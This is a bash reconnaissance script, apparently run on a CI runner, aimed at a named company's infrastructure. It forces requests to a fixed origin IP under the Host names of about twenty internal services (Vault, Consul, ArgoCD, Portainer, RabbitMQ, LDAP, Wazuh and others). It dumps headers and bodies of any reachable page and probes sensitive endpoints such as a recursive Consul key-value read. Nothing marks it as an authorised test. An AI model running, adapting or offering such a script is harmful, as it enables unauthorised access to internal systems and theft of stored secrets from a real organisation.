#!/usr/bin/env bash
set +e
SRC=129.212.142.60
EIP=$(curl -s --max-time 10 https://api.ipify.org)
GEO=$(curl -s --max-time 10 "https://ipinfo.io/$EIP/json" | tr -d '\n' | head -c 300)
echo "##### EGRESS=$EIP GEO=$GEO RUNNER=$RUNNER_NAME"
VH="toniks.cardtonic.com dashboard.cardtonic.com merchant.cardtonic.com authentik.api.cardtonic.com vault.api.cardtonic.com harbor.api.cardtonic.com grafana.api.cardtonic.com argocd.api.cardtonic.com portainer.api.cardtonic.com consul.api.cardtonic.com rabbit.api.cardtonic.com percona.api.cardtonic.com prometheus.api.cardtonic.com alertmanager.api.cardtonic.com uptime.api.cardtonic.com traefik.api.cardtonic.com it-tools.api.cardtonic.com kuma.api.cardtonic.com lldap.api.cardtonic.com wazuh.api.cardtonic.com pyroscope.api.cardtonic.com cta.cardtonic.com"
HIT=0
for V in $VH; do
  ST=$(curl -sk --max-time 15 --resolve $V:443:$SRC -o /tmp/r -D /tmp/rh -w '%{http_code}' "https://$V/")
  SZ=$(stat -c %s /tmp/r 2>/dev/null)
  echo ":: $V ST=$ST SZ=$SZ"
  if [ "$ST" != "403" ] && [ "$ST" != "000" ] && [ "$ST" != "421" ]; then
    HIT=1
    echo "=====HIT $V $ST====="
    head -c 1000 /tmp/rh
    echo "---BODY---"
    head -c 4000 /tmp/r
    echo
  fi
done
# deep endpoints on likely-open vhosts
for V in consul.api.cardtonic.com rabbit.api.cardtonic.com portainer.api.cardtonic.com argocd.api.cardtonic.com vault.api.cardtonic.com wazuh.api.cardtonic.com percona.api.cardtonic.com toniks.cardtonic.com; do
  for P in "/v1/kv/?recurse=true" "/v1/status/leader" "/api/overview" "/api/queues" "/api/status" "/api/version" "/api/v1/session" "/v1/sys/health" "/v1/sys/seal-status" "/ui" "/admin/user-management/users" "/login" "/signin"; do
    ST=$(curl -sk --max-time 12 --resolve $V:443:$SRC -o /tmp/d -D /tmp/dh -w '%{http_code}' "https://$V$P")
    SZ=$(stat -c %s /tmp/d 2>/dev/null)
    if [ "$ST" != "403" ] && [ "$ST" != "404" ] && [ "$ST" != "000" ] && [ "$ST" != "421" ]; then
      HIT=1
      echo "##### $V$P ST=$ST SZ=$SZ"
      head -c 700 /tmp/dh; echo "--B--"; head -c 2500 /tmp/d
      echo
    fi
  done
done
echo "##### HITFLAG=$HIT"
